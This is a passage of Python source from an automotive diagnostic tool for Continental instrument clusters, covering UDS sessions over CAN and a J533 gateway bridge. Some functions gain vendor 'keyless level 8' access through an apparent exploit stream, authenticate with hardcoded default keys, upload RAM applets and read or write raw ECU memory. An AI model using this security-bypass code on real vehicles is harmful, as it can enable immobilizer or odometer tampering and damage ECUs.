        if not (self.via_gateway or self.ecu_kind == "kombi"):
            return False
        if getattr(self.bus, "uds_only", False):
            return True
        nonraw = getattr(self.bus, "nonraw", None)
        return bool(nonraw) and self.UDS_TX_ID not in nonraw

    def request_uds(
        self,
        uds_payload: bytes,
        expected_sid: int | None = None,
        *,
        timeout: float = 2.0,
        allow_pending: bool = True,
        max_pending: float | None = None,
    ) -> bytes:
        """Send UDS request on `0x714` and return validated response from `0x77E`, waiting through NRC `0x78`."""
        req = bytes(uds_payload)
        if not req:
            raise ValueError("Empty UDS payload")
        req_sid = req[0]
        if expected_sid is None:
            expected_sid = (req_sid + 0x40) & 0xFF
        if self._needs_hw_uds():
            with self.uds_session() as active:
                if not active:
                    raise TimeoutError(f"UDS response timeout ({timeout:.1f}s) for {req[:8].hex()}")
                self._write_uds_jsonl("uds_tx", self.UDS_TX_ID, req)
                self.tx_frames += 1
                hw_timeout = max_pending if (allow_pending and max_pending is not None) else timeout
                try:
                    resp = self.bus.request_uds(req, timeout=hw_timeout, allow_pending=allow_pending)
                except BaseException as exc:
                    if getattr(exc, "was_pending", False) and isinstance(exc, TimeoutError) and "pending (0x78)" not in str(exc):
                        pend_exc = TimeoutError(f"UDS pending (0x78) timeout ({hw_timeout:.1f}s) for {req[:8].hex()}")
                        pend_exc.was_pending = True  # type: ignore[attr-defined]
                        self._write_uds_jsonl("uds_err", self.UDS_TX_ID, req, error=f"{type(pend_exc).__name__}: {pend_exc}")
                        raise pend_exc from exc
                    self._write_uds_jsonl("uds_err", self.UDS_TX_ID, req, error=f"{type(exc).__name__}: {exc}")
                    raise
                self._write_uds_jsonl("uds_rx", self.UDS_RX_ID, resp)
                self.rx_frames += 1
                return _checked_response(req_sid, resp, expected_sid, req=req)
        self.drain_rx(quick=True)
        self.send_uds(req)
        want = positive_prefix(req) if expected_sid == ((req_sid + 0x40) & 0xFF) else bytes([expected_sid])
        now0 = time.monotonic()
        deadline = now0 + timeout
        pending_cap = (now0 + max_pending) if max_pending is not None else None
        wait = max(timeout, 2.5)
        saw_pending = False
        while True:
            rem = deadline - time.monotonic()
            if rem <= 0:
                if saw_pending:
                    pend_to = max_pending if max_pending is not None else timeout
                    pend_exc = TimeoutError(f"UDS pending (0x78) timeout ({pend_to:.1f}s) for {req[:8].hex()}")
                    pend_exc.was_pending = True  # type: ignore[attr-defined]
                    raise pend_exc
                raise TimeoutError(f"UDS response timeout ({timeout:.1f}s) for {req[:8].hex()}")
            try:
                resp = self.receive_uds(timeout=min(wait, rem))
            except TimeoutError as rx_to:
                if saw_pending:
                    pend_to = max_pending if max_pending is not None else timeout
                    pend_exc = TimeoutError(f"UDS pending (0x78) timeout ({pend_to:.1f}s) for {req[:8].hex()}")
                    pend_exc.was_pending = True  # type: ignore[attr-defined]
                    raise pend_exc from rx_to
                raise
            if not resp:
                continue
            if resp[0] == 0x7F:
                if len(resp) >= 2 and resp[1] != req_sid:
                    continue
                if allow_pending and len(resp) >= 3 and resp[1] == req_sid and resp[2] == 0x78:
                    saw_pending = True
                    now_p = time.monotonic()
                    if pending_cap is not None and now_p >= pending_cap:
                        pend_exc = TimeoutError(f"UDS pending (0x78) timeout ({max_pending:.1f}s) for {req[:8].hex()}")
                        pend_exc.was_pending = True  # type: ignore[attr-defined]
                        raise pend_exc
                    next_dl = now_p + P2_STAR_WAIT
                    if pending_cap is not None:
                        next_dl = min(next_dl, pending_cap)
                    deadline = max(deadline, next_dl)
                    wait = min(P2_STAR_WAIT, max(0.05, deadline - now_p))
                    continue
                return _checked_response(req_sid, resp, expected_sid, req=req)
            if not resp.startswith(want):
                continue
            return _checked_response(req_sid, resp, expected_sid, req=req)


# ────────────────────────────── Active Session Registry ──────────────────────────────

_ACTIVE_LINK_LOCK = threading.Lock()
_ACTIVE_LINK: FpkeCanLink | None = None

_BROKEN_SERIAL_ERROR_TOKENS: tuple[str, ...] = (
    "clearcommerror",
    "device does not recognize the command",
    "port is closed",
    "port that is not open",
    "attempting to use a port that is not open",
    "device not configured",
    "input/output error",
    "handle is invalid",
    "device disconnected",
)


def _is_broken_serial_bus_error(exc: BaseException | None) -> bool:
    """Return True when `exc` indicates a dropped/closed USB-serial or CAN adapter handle (#383)."""
    seen: set[int] = set()
    cur: BaseException | None = exc
    while cur is not None and id(cur) not in seen:
        seen.add(id(cur))
        cls = type(cur)
        cls_name = cls.__name__.lower()
        mod_name = (cls.__module__ or "").lower()
        msg = str(cur).lower()
        if "serialexception" in cls_name or ("serial" in mod_name and "timeout" not in cls_name):
            return True
        if isinstance(cur, OSError):
            winerr = getattr(cur, "winerror", None)
            errn = getattr(cur, "errno", None)
            if winerr in {5, 6, 22, 31, 433, 1167}:
                return True
            if errn in {errno.EBADF, errno.EIO, errno.ENODEV, errno.ENXIO}:
                return True
        if isinstance(cur, (OSError, PermissionError, can.CanError)) and any(
            tok in msg for tok in _BROKEN_SERIAL_ERROR_TOKENS
        ):
            return True
        if any(tok in msg for tok in _BROKEN_SERIAL_ERROR_TOKENS):
            return True
        cur = cur.__cause__ or cur.__context__
    return False


def _fpke_link_bus_healthy(link: FpkeCanLink) -> bool:
    """Verify that an active `FpkeCanLink`'s owned serial/CAN transport handle is still open and responsive."""
    if link.is_closed or getattr(link, "_bus_broken", False):
        return False
    bus = getattr(link, "bus", None)
    if bus is None:
        return False
    if getattr(bus, "spent", False) or getattr(bus, "_is_shutdown", False) or getattr(bus, "_closed", False):
        link._bus_broken = True
        return False
    if not getattr(link, "_owns_bus", True):
        return True
    slcan_port = getattr(bus, "serialPortOrig", None) or getattr(bus, "ser", None)
    if slcan_port is not None:
        if not getattr(slcan_port, "is_open", True):
            link._bus_broken = True
            return False
        tx_lock = getattr(link, "_tx_lock", None)
        acquired = tx_lock.acquire(blocking=False) if tx_lock is not None else False
        try:
            if acquired or tx_lock is None:
                _ = getattr(slcan_port, "in_waiting", 0)
        except Exception:
            link._bus_broken = True
            return False
        finally:
            if acquired and tx_lock is not None:
                tx_lock.release()
    return True


def get_active_fpke_link(
    port: str | None = None,
    interface: str | None = None,
    *,
    ecu_kind: str | None = None,
) -> FpkeCanLink | None:
    """Return the currently open `FpkeCanLink` if it is alive (and matches `port`/`interface`/`ecu_kind` when specified)."""
    stale: FpkeCanLink | None = None
    with _ACTIVE_LINK_LOCK:
        link = _ACTIVE_LINK
        if link is None or link.is_closed:
            return None
        if not _fpke_link_bus_healthy(link):
            stale = link
            globals()["_ACTIVE_LINK"] = None
        else:
            if port is not None and link.port != port:
                return None
            if interface is not None and link.interface != interface:
                return None
            if ecu_kind is not None and getattr(link, "ecu_kind", "fpke") != ecu_kind:
                return None
            return link
    if stale is not None and not stale.is_closed:
        with contextlib.suppress(Exception):
            stale.close()
    return None


def set_active_fpke_link(link: FpkeCanLink | None) -> None:
    """Register `link` as the active persistent FPK_E CAN session link, closing any previous link."""
    global _ACTIVE_LINK
    with _ACTIVE_LINK_LOCK:
        old = _ACTIVE_LINK
        _ACTIVE_LINK = link
    if old is not None and old is not link and not old.is_closed:
        with contextlib.suppress(Exception):
            old.close()


def close_active_fpke_link() -> None:
    """Close and clear the active persistent FPK_E CAN session link."""
    set_active_fpke_link(None)


def open_or_reuse_fpke_link(
    port: str,
    *,
    interface: str = "slcan",
    log_path: Path | None = None,
    bus: Any | None = None,
    via_gateway: bool = False,
    ecu_kind: str = "fpke",
) -> FpkeCanLink:
    """Reuse the open `FpkeCanLink` for `(port, interface, via_gateway, ecu_kind)` if available, or open a new persistent link."""
    global _ACTIVE_LINK
    with _ACTIVE_LINK_LOCK:
        cur = _ACTIVE_LINK
        if (
            cur is not None
            and not cur.is_closed
            and (bus is not None or _fpke_link_bus_healthy(cur))
            and cur.port == port
            and cur.interface == interface
            and cur.via_gateway == bool(via_gateway)
            and getattr(cur, "ecu_kind", "fpke") == ecu_kind
            and (bus is None or cur.bus is bus)
        ):
            if log_path is not None:
                cur.attach_log(log_path)
            return cur
        _ACTIVE_LINK = None
    if cur is not None and not cur.is_closed:
        with contextlib.suppress(Exception):
            cur.close()
    new_link = FpkeCanLink(
        port,
        interface=interface,
        log_path=log_path,
        bus=bus,
        via_gateway=via_gateway,
        ecu_kind=ecu_kind,
    )
    superseded: FpkeCanLink | None = None
    with _ACTIVE_LINK_LOCK:
        superseded = _ACTIVE_LINK
        _ACTIVE_LINK = new_link
    if superseded is not None and superseded is not new_link and not superseded.is_closed:
        with contextlib.suppress(Exception):
            superseded.close()
    return new_link


@contextlib.contextmanager
def _managed_fpke_link(
    port: str,
    *,
    interface: str = "slcan",
    log_path: Path | None = None,
    bus: Any | None = None,
    keep_open: bool = False,
    via_gateway: bool = False,
    ecu_kind: str = "fpke",
    sw_profile: str | None = None,
    fallback_sw_profile: str | None = None,
) -> Iterator[FpkeCanLink]:
    """Yield an `FpkeCanLink`, keeping it open on exit when `keep_open=True` or when reusing an active session."""
    norm_sw = fpke_get_profile(sw_profile)["name"] if sw_profile else None
    norm_fb = (
        fallback_sw_profile.strip().lower()
        if (fallback_sw_profile and fallback_sw_profile.strip().lower() in FPKE_PROFILES)
        else None
    )
    active = get_active_fpke_link(port, interface, ecu_kind=ecu_kind)
    reused = (
        active is not None
        and active.via_gateway == bool(via_gateway)
        and (bus is None or getattr(active, "bus", None) is bus)
    )
    if keep_open or reused:
        lnk = open_or_reuse_fpke_link(
            port,
            interface=interface,
            log_path=log_path,
            bus=bus,
            via_gateway=via_gateway,
            ecu_kind=ecu_kind,
        )
        if norm_sw is not None:
            lnk._explicit_sw_profile = norm_sw
            lnk.sw_profile = norm_sw
            lnk._stack_profile_verified = False
            lnk._resolved_saved_return = None
        if norm_fb is not None:
            lnk._fallback_sw_profile = norm_fb
        try:
            yield lnk
        except Exception as exc:
            annotate_can_failure(exc, lnk)
            if bus is None and _is_broken_serial_bus_error(exc):
                lnk._bus_broken = True
                with contextlib.suppress(Exception):
                    close_active_fpke_link()
            raise
    else:
        with FpkeCanLink(
            port,
            interface=interface,
            log_path=log_path,
            bus=bus,
            via_gateway=via_gateway,
            ecu_kind=ecu_kind,
            sw_profile=norm_sw,
        ) as link:
            link._fallback_sw_profile = norm_fb
            uds_fn = getattr(link, "uds_session", None)
            use_hw = callable(uds_fn) and (via_gateway or _link_uses_hw_uds(link))
            with (uds_fn() if use_hw else contextlib.nullcontext()):
                yield link


def _auto_detect_j533_gateway_for_fpke(
    port: str,
    *,
    interface: str,
    bus: Any | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bool, bool] | None:
    """Probe `0x710 -> 0x77A` for a `19 J533` gateway when an FPK_E operation starts over `dpdu` without a prior bus scan."""
    from contitool.can.bridge import bridge_bus_ok
    from contitool.can.ecus import _build_gateway_ecu, _probe_uds_1003

    close_active_fpke_link()
    try:
        with J533CanLink(port, interface=interface, bus=bus) as gw_link:
            gw_ok, gw_fbl = _probe_uds_1003(gw_link, 0x710, 0x77A, timeout=0.45 if bus is not None else 0.8)
            if not gw_ok:
                return None
            gateway = _build_gateway_ecu(gw_link, gw_fbl, reporter)
            adapter_ok = (
                bridge_bus_ok(interface, gw_link.bus)
                if (bus is None or hasattr(gw_link.bus, "every_id_raw"))
                else True
            )
            bridge_ok = (gateway.unsupported is None) and (not gateway.in_fbl) and adapter_ok
            reporter.info(
                tr(
                    "can.ecus.found_gateway_19_part_number_sw_version",
                    part_number=gateway.part_number,
                    sw_version=(
                        tr("can.ecus.sw_sw_version", sw_version=gateway.sw_version) if gateway.sw_version else ""
                    ),
                    in_fbl=(tr("can.ecus.fbl_bootloader") if gateway.in_fbl else ""),
                )
            )
            if gateway.unsupported:
                reporter.warning(gateway.unsupported)
            return True, bridge_ok
    except Exception:
        return None


@contextlib.contextmanager
def _managed_fpke_session(
    port: str,
    *,
    interface: str = "slcan",
    log_path: Path | None = None,
    bus: Any | None = None,
    keep_open: bool = False,
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    needs_level8: bool = True,
    sw_profile: str | None = None,
    fallback_sw_profile: str | None = None,
    backup_dflash_fallback: bool = False,
    reporter: OperationReporter = NULL_REPORTER,
) -> Iterator[tuple[FpkeCanLink, bool]]:
    """Open an FPK_E CAN session over either direct CAN or a J533 gateway (with automatic Level-2 RAM-Bridge).

    Yields `(link, bridged)`:
      - `via_gateway=False`: behaves identically to `_managed_fpke_link` (`bridged=False`), except on `dpdu`
        (VAS 6154 / VNCI) where `19 J533` (`0x710 -> 0x77A`) is auto-probed so offline-opened backups work directly.
      - `via_gateway=True, needs_level8=False`: pure UDS `0x714/0x77E` through the gateway (`bridged=False`).
      - `via_gateway=True, needs_level8=True`: first checks if vendor level 8 is already open over normal UDS
        through the gateway; if so, runs directly over UDS without disrupting the gateway (`bridged=False`).
        Otherwise, enters `J533CanBridge` (`ch3 Diag CAN ↔ ch{gateway_channel}`) so 29-bit `0x1BFCA2xx`/`0x17FA0E14`
        pass transparently, runs the operation, and resets J533 cleanly back to Application on exit (`bridged=True`).
    """
    norm_sw = fpke_get_profile(sw_profile)["name"] if sw_profile else None
    norm_fb = (
        fallback_sw_profile.strip().lower()
        if (fallback_sw_profile and fallback_sw_profile.strip().lower() in FPKE_PROFILES)
        else None
    )
    if not via_gateway and interface == "dpdu" and (bus is None or hasattr(bus, "every_id_raw")):
        detected_gw = _auto_detect_j533_gateway_for_fpke(
            port,
            interface=interface,
            bus=bus,
            reporter=reporter,
        )
        if detected_gw is not None:
            via_gateway, detected_bridge = detected_gw
            gateway_bridge = bool(gateway_bridge or detected_bridge)
            gateway_channel = int(gateway_channel or 0)
    if not via_gateway:
        with _managed_fpke_link(
            port,
            interface=interface,
            log_path=log_path,
            bus=bus,
            keep_open=keep_open,
            via_gateway=False,
            sw_profile=norm_sw,
            fallback_sw_profile=norm_fb,
        ) as link:
            if backup_dflash_fallback:
                link._backup_dflash_fallback = True  # type: ignore[attr-defined]
            yield link, False
        return

    if not needs_level8:
        with _managed_fpke_link(
            port,
            interface=interface,
            log_path=log_path,
            bus=bus,
            keep_open=keep_open,
            via_gateway=True,
            sw_profile=norm_sw,
            fallback_sw_profile=norm_fb,
        ) as link:
            if backup_dflash_fallback:
                link._backup_dflash_fallback = True  # type: ignore[attr-defined]
            yield link, False
        return

    # Probe whether vendor level 8 is already active over normal J533 UDS before disrupting the gateway
    close_active_fpke_link()
    gateway_sends_stream = bool(gateway_bridge and bus is None)
    burst_profile: str | None = None
    probe = FpkeCanLink(port, interface=interface, log_path=log_path, bus=bus, via_gateway=True, sw_profile=norm_sw)
    probe._fallback_sw_profile = norm_fb
    if backup_dflash_fallback:
        probe._backup_dflash_fallback = True  # type: ignore[attr-defined]
    keep_probe_open = False
    try:
        # On a fresh D-PDU session (e.g. CLI without a prior bus scan), probe the gateway (0x710 -> 0x77A)
        # so healthy RawMode VCIs stay unprimed even if the cluster on 0x714 is asleep or slow to wake;
        # J533CanLink.request_uds() triggers fallback_from_silent_raw() itself if 0x710 gets no reply.
        if (
            bus is None
            and interface == "dpdu"
            and not getattr(probe.bus, "_raw_rx_verified", False)
            and callable(getattr(probe.bus, "fallback_from_silent_raw", None))
        ):
            from contitool.can.transport import J533CanLink

            with J533CanLink(port, interface=interface, bus=probe.bus) as gw_probe:
                with contextlib.suppress(TimeoutError, UdsNegativeResponse, UnexpectedUdsResponse):
                    gw_probe.request_uds(b"\x10\x03", 0x50, timeout=0.8)
        already_l8 = False
        try:
            already_l8 = fpke_check_level8(probe, timeout=0.6) is not None
        except Exception:
            already_l8 = False
        if already_l8:
            reporter.info(
                tr("can.fpke.vendor_level_8_already_active_running_directly")
            )
            if keep_open:
                set_active_fpke_link(probe)
                keep_probe_open = True
            try:
                yield probe, False
            except Exception as exc:
                annotate_can_failure(exc, probe)
                raise
            return

        # A VAS 6154 sends one frame per 3-7 ms, too slow for the level-8 stream: the gateway sends it instead, so the
        # table (which depends on the firmware profile) goes into its RAM with the bridge applet. When live DIDs are
        # wiped on a corrupted cluster, fall back to an explicit or backup-inferred profile.
        burst_profile = (norm_sw or _read_sw_profile(probe) or norm_fb) if gateway_sends_stream else None
        probe_pn = getattr(probe, "_last_ident_pn", "")
        sup_pre = _check_fpke_link_support(probe, reporter=reporter)
        if sup_pre.get("non_continental") or sup_pre.get("fpk_basic_entry"):
            raise RuntimeError(
                str(
                    sup_pre.get("warning")
                    or tr("can.fpke.connected_instrument_cluster_not_continental_unit")
                )
            )
    finally:
        if not keep_probe_open and not probe.is_closed:
            probe.close()
    if gateway_sends_stream and burst_profile is None:
        raise RuntimeError(
            tr("can.fpke.instrument_cluster_did_not_report_its_software")
        )
    if not gateway_bridge:
        raise RuntimeError(
            tr("can.fpke.keyless_level_8_access_fpk_e_instrument")
        )

    import contitool.can.bridge as _bridge_mod

    fpke_rx_filter = (
        (FPKE_UDS_RX_ID, False),
        (FPKE_STREAM_RX_ID, False),
        (FPKE_ARM_RESPONSE_ID, True),
        (FPKE_CF_CH9_ID, True),
    )
    burst_tpl_profile = (
        _fpke_stream_template_profile(
            burst_profile,
            probe_pn,
            getattr(probe, "_last_ident_odx", ""),
        )
        if (burst_profile and norm_sw is None)
        else burst_profile
    )
    with contextlib.ExitStack() as bridge_stack:
        bridge = bridge_stack.enter_context(
            _bridge_mod.j533_can_bridge(
                port,
                interface=interface,
                target_channel=gateway_channel,
                log_path=None,
                bus=bus,
                burst_frames=fpke_level8_frames(burst_tpl_profile) if burst_tpl_profile else None,
                target_rx_filter=fpke_rx_filter,
                reporter=reporter,
            )
        )
        with FpkeCanLink(
            port,
            interface=interface,
            log_path=log_path,
            bus=bridge.bus,
            via_gateway=False,
            sw_profile=norm_sw or burst_profile,
        ) as br_link:
            br_link._explicit_sw_profile = norm_sw
            br_link._fallback_sw_profile = norm_fb
            if backup_dflash_fallback:
                br_link._backup_dflash_fallback = True  # type: ignore[attr-defined]
            if burst_profile:
                br_link.gateway_burst = bridge.fire_burst
                br_link.gateway_burst_profile = burst_profile
                br_link._gateway_burst_tpl_profile = burst_tpl_profile  # type: ignore[attr-defined]

                def _reload_gateway_burst(cand_name: str) -> None:
                    br_link.stop_drive_simulation()
                    br_link.stop_keepalive()
                    if getattr(br_link, "_attached_bus_trace", False) and getattr(br_link, "bus", None) is not None:
                        _session_log.detach_bus_trace(br_link.bus)
                        br_link._attached_bus_trace = False
                    br_link.gateway_burst = None
                    bridge_stack.close()
                    new_bridge = bridge_stack.enter_context(
                        _bridge_mod.j533_can_bridge(
                            port,
                            interface=interface,
                            target_channel=gateway_channel,
                            log_path=None,
                            bus=bus,
                            burst_frames=fpke_level8_frames(cand_name),
                            target_rx_filter=fpke_rx_filter,
                            reporter=reporter,
                        )
                    )
                    br_link.bus = new_bridge.bus
                    if (
                        _session_log.active_session() is not None
                        and not getattr(br_link.bus, "_contitool_native_trace", False)
                        and not getattr(br_link.bus, "_contitool_session_traced", False)
                    ):
                        _session_log.attach_bus_trace(
                            br_link.bus,
                            f"{interface or 'bus'}:{port or 'injected'}",
                            emit_open=False,
                        )
                        br_link._attached_bus_trace = bool(getattr(br_link.bus, "_contitool_session_traced", False))
                    br_link.gateway_burst = new_bridge.fire_burst
                    br_link.gateway_burst_profile = cand_name
                    br_link._gateway_burst_tpl_profile = cand_name  # type: ignore[attr-defined]

                br_link._reload_gateway_burst = _reload_gateway_burst  # type: ignore[attr-defined]
            yield br_link, True


def can_fpke_run_level8_action(
    port: str,
    action: Any,
    *,
    interface: str = "slcan",
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    keep_open: bool = True,
    bus: Any | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> Any:
    """Run an FPK_E callback `action(link)` or `action(link, reporter)` that requires vendor level 8."""
    accepts_reporter = False
    try:
        sig = inspect.signature(action)
        pos_params = [
            p
            for p in sig.parameters.values()
            if p.kind in (inspect.Parameter.POSITIONAL_ONLY, inspect.Parameter.POSITIONAL_OR_KEYWORD)
        ]
        has_varargs = any(p.kind == inspect.Parameter.VAR_POSITIONAL for p in sig.parameters.values())
        accepts_reporter = has_varargs or len(pos_params) >= 2
    except (TypeError, ValueError):
        accepts_reporter = False

    with _managed_fpke_session(
        port,
        interface=interface,
        bus=bus,
        keep_open=keep_open and not via_gateway,
        via_gateway=via_gateway,
        gateway_bridge=gateway_bridge,
        gateway_channel=gateway_channel,
        needs_level8=True,
        reporter=reporter,
    ) as (link, _bridged):
        if accepts_reporter:
            return action(link, reporter)
        return action(link)


# ────────────────────────────── Protocol Primitives (Level 8, FD11, 0x23, 0x3D) ──────────────────────────────


def _reenter_session_1060(link: FpkeCanLink) -> None:
    """Re-enter diagnostic session `10 60` after an `S3` timeout or MCU watchdog reset, restoring FD11, IDAUTH, and active applet."""
    has_fd11_rec = getattr(link, "_fpke_fd11_recovery", None) is not None
    max_s_tries = 6 if has_fd11_rec else 3
    for _s_try in range(max_s_tries):
        try:
            with (link.paused_keepalive() if has_fd11_rec else contextlib.nullcontext()):
                link.request_uds(b"\x10\x03", 0x50, timeout=0.8)
                link.request_uds(b"\x10\x60", 0x50, timeout=1.0)
            break
        except Exception:
            if _s_try == max_s_tries - 1:
                raise
            time.sleep(0.12)
    if getattr(link, "ecu_kind", "") == "kombi":
        sl7_key = getattr(link, "_kombi_sl7_key", None)
        if isinstance(sl7_key, bytes) and len(sl7_key) == 16:
            with contextlib.suppress(Exception):
                from contitool.can.kombi import kombi_authenticate_fd11

                kombi_authenticate_fd11(link, sl7_key, level=7, allow_virgin_fallback=True)
        return

    fd11_rec = getattr(link, "_fpke_fd11_recovery", None)
    if isinstance(fd11_rec, tuple) and len(fd11_rec) == 2:
        rec_lvl, rec_key = fd11_rec
        if isinstance(rec_lvl, int) and isinstance(rec_key, bytes) and len(rec_key) == 16:
            from contitool.core.kombi import KOMBI_VIRGIN_ROM_FD11_ID, KOMBI_VIRGIN_ROM_SL6_KEY, KOMBI_VIRGIN_ROM_SL7_KEY

            fd11_bundle_saved = getattr(link, "_fpke_fd11_bundle", None) or {}
            b_fid = str(fd11_bundle_saved.get("fd11_id") or "").strip().lower()
            b_key = fd11_bundle_saved.get("l7" if rec_lvl == 7 else "l6")
            transition_to_stream_l8 = False
            for _fd_try in range(2):
                try:
                    with link.paused_keepalive():
                        if _fd_try > 0:
                            with contextlib.suppress(Exception):
                                link.request_uds(b"\x10\x03", 0x50, timeout=0.8)
                            link.request_uds(b"\x10\x60", 0x50, timeout=1.0)
                        t16 = bytes(range(16))
                        t8 = bytes(range(0x10, 0x18))
                        ch_r = link.request_uds(b"\x2e\xfd\x11\x03" + t16 + t8 + bytes([rec_lvl]), 0x6E, timeout=1.8)
                        key_use = rec_key
                        if len(ch_r) == 26 and ch_r[:3] == b"\x6e\xfd\x11":
                            id_r = bytes(ch_r[11:26])
                            if id_r == FPKE_VIRGIN_ROM_FD11_ID:
                                key_use = FPKE_VIRGIN_ROM_SL7_KEY if rec_lvl == 7 else FPKE_VIRGIN_ROM_SL6_KEY
                            elif id_r == KOMBI_VIRGIN_ROM_FD11_ID:
                                key_use = KOMBI_VIRGIN_ROM_SL7_KEY if rec_lvl == 7 else KOMBI_VIRGIN_ROM_SL6_KEY
                            elif id_r == b"\xff" * 15:
                                key_use = b"\xff" * 16
                            elif id_r == b"\x00" * 15:
                                key_use = b"\x00" * 16
                            elif b_fid and id_r.hex().lower() == b_fid and isinstance(b_key, bytes) and len(b_key) == 16:
                                key_use = b_key
                        _fpke_auth_fd11_level(link, key_use, level=rec_lvl, challenge=ch_r)
                        link._fpke_fd11_recovery = (rec_lvl, key_use)
                        if getattr(link, "_fpke_fd11_elevated_l8", False):
                            prof_r = _resolve_link_profile(link)
                            lvl_req = (
                                b"\x3d\x44"
                                + int(prof_r["level_address"]).to_bytes(4, "big")
                                + b"\x00\x00\x00\x01\x08"
                            )
                            try:
                                link.request_uds(lvl_req, 0x7D, timeout=1.2)
                            except UdsNegativeResponse as exc_l8:
                                if exc_l8.sid == 0x3D and exc_l8.nrc == 0x33 and rec_lvl == 7:
                                    if getattr(link, "_dflash_write_committed", False):
                                        # Never run `2E FDE3` after DataFlash restore has already written EEL 0x68;
                                        # switch to standard keyless Level-8 stream on the newly healed cluster instead.
                                        transition_to_stream_l8 = True
                                        break
                                    with contextlib.suppress(Exception):
                                        link.request_uds(
                                            b"\x2e\xfd\xe3",
                                            0x6E,
                                            timeout=1.6,
                                            allow_pending=True,
                                            max_pending=1.6,
                                        )
                                    link.request_uds(lvl_req, 0x7D, timeout=1.2)
                                else:
                                    raise
                    break
                except Exception:
                    if _fd_try == 0:
                        time.sleep(0.12)
                        continue
            if transition_to_stream_l8 and (
                link.gateway_burst is not None or link.interface in FPKE_NATIVE_INTERFACES
            ):
                link._fpke_fd11_recovery = None
                link._fpke_fd11_elevated_l8 = False
                fpke_establish_level8(link, wake_seconds=0.0, post_exploit_sleep=0.5)

    if getattr(link, "_in_reenter_1060", False):
        return
    link._in_reenter_1060 = True
    try:
        saved_app = getattr(link, "_active_applet_image", None)
        active_idcode = getattr(link, "_active_idauth_idcode", None)
        if isinstance(active_idcode, bytes) and len(active_idcode) == 16:
            with contextlib.suppress(Exception):
                idst_now = link.request_uds(
                    b"\x23\x44" + IDST_ADDR.to_bytes(4, "big") + b"\x00\x00\x00\x04",
                    0x63,
                    timeout=1.2,
                )[1:]
                if idst_now != b"\x00\x00\x00\x00":
                    link._active_applet_image = None
                    try:
                        fpke_idauth(link, active_idcode)
                    finally:
                        link._active_applet_image = saved_app
        if isinstance(saved_app, tuple) and len(saved_app) == 2:
            app_addr, app_bytes = saved_app
            with contextlib.suppress(Exception):
                link.request_uds(
                    b"\x3d\x44"
                    + int(app_addr).to_bytes(4, "big")
                    + len(app_bytes).to_bytes(4, "big")
                    + bytes(app_bytes),
                    0x7D,
                    timeout=2.0,
                )
    finally:
        link._in_reenter_1060 = False


def _link_uses_hw_uds(link: Any) -> bool:
    if bool(getattr(link, "_hw_uds", False)):
        return True
    fn = getattr(link, "_needs_hw_uds", None)
    return bool(fn()) if callable(fn) else False


def fpke_read_memory_0x23(link: FpkeCanLink, address: int, size: int, *, timeout: float = 4.0) -> bytes:
    """Read `size` bytes at `address` via UDS `23 44 <addr:4BE> <size:4BE>`, verifying SID `0x63` and exact length."""
    req = b"\x23\x44" + address.to_bytes(4, "big") + size.to_bytes(4, "big")
    eff_timeout = (
        max(float(timeout), 35.0)
        if ((address & 0xFFFF0000) == 0xEF000000 and _link_uses_hw_uds(link))
        else float(timeout)
    )
    reauthed = False
    busy_retries = 0
    io_retries = 0
    while True:
        try:
            resp = link.request_uds(req, 0x63, timeout=eff_timeout)
            data = resp[1:]
            if len(data) != size:
                raise RuntimeError(
                    f"Short UDS 0x23 memory read at 0x{address:08X}: got {len(data)} != {size} bytes"
                )
            return data
        except UdsNegativeResponse as exc:
            if exc.nrc == 0x21 and busy_retries < 3:
                busy_retries += 1
                time.sleep(0.25 * busy_retries)
                continue
            if (
                exc.nrc in (0x7E, 0x7F)
                or (exc.nrc == 0x33 and getattr(link, "_fpke_fd11_recovery", None) is not None)
            ) and not reauthed:
                reauthed = True
                try:
                    _reenter_session_1060(link)
                except Exception:
                    raise exc from None
                continue
            raise
        except (TimeoutError, can.CanOperationError, UnexpectedUdsResponse, RuntimeError) as exc:
            if getattr(getattr(link, "bus", None), "spent", False) or io_retries >= 3:
                raise
            is_isotp_err = isinstance(exc, UnexpectedUdsResponse) or (
                isinstance(exc, (RuntimeError, TimeoutError))
                and any(
                    tok in str(exc).lower()
                    for tok in ("iso-tp", "consecutiveframe", "short uds 0x23", "flowcontrol")
                )
            )
            if isinstance(exc, RuntimeError) and not is_isotp_err:
                raise
            with contextlib.suppress(Exception):
                link.drain_until_quiet(link.UDS_RX_ID, quiet_window=0.03, max_wait=0.35)
            if not is_isotp_err:
                # Plain no-frame TimeoutError / CanOperationError: verify ECU is still reachable via quick 3E 00
                # so genuinely disconnected targets fail fast instead of multiplying full timeouts.
                # On FD11 recovery targets in a ~1.5s watchdog reboot cycle (~0.47s dark gap), poll across the gap.
                alive = False
                probe_rounds = 4 if getattr(link, "_fpke_fd11_recovery", None) is not None else 1
                for _pr in range(probe_rounds):
                    with contextlib.suppress(Exception):
                        tp = link.request_uds(b"\x3e\x00", 0x7E, timeout=0.45)
                        alive = bool(tp and tp[0] == 0x7E)
                    if alive:
                        break
                    if _pr + 1 < probe_rounds:
                        time.sleep(0.12)
                if not alive:
                    raise
            io_retries += 1
            if (io_retries >= 2 or getattr(link, "_fpke_fd11_recovery", None) is not None) and not reauthed:
                with contextlib.suppress(Exception):
                    _reenter_session_1060(link)
                    reauthed = True
            continue


def fpke_write_memory_0x3d(link: FpkeCanLink, address: int, data: bytes, *, timeout: float = 6.0) -> None:
    """Write `data` to RAM/EEL `address` via UDS `3D 44 <addr:4BE> <len:4BE> <data>`."""
    req = b"\x3d\x44" + address.to_bytes(4, "big") + len(data).to_bytes(4, "big") + bytes(data)
    eff_timeout = (
        max(float(timeout), 35.0)
        if ((address & 0xFFFF0000) == 0xEF000000 and _link_uses_hw_uds(link))
        else float(timeout)
    )
    reauthed = False
    busy_retries = 0
    io_retries = 0
    while True:
        try:
            link.request_uds(req, 0x7D, timeout=eff_timeout)
            return
        except UdsNegativeResponse as exc:
            if exc.nrc == 0x21 and busy_retries < 3:
                busy_retries += 1
                time.sleep(0.35 * busy_retries)
                continue
            if (
                exc.nrc in (0x7E, 0x7F)
                or (exc.nrc == 0x33 and getattr(link, "_fpke_fd11_recovery", None) is not None)
            ) and not reauthed:
                reauthed = True
                try:
                    _reenter_session_1060(link)
                except Exception:
                    raise exc from None
                continue
            raise
        except (TimeoutError, can.CanOperationError, UnexpectedUdsResponse) as exc:
            if (
                getattr(getattr(link, "bus", None), "spent", False)
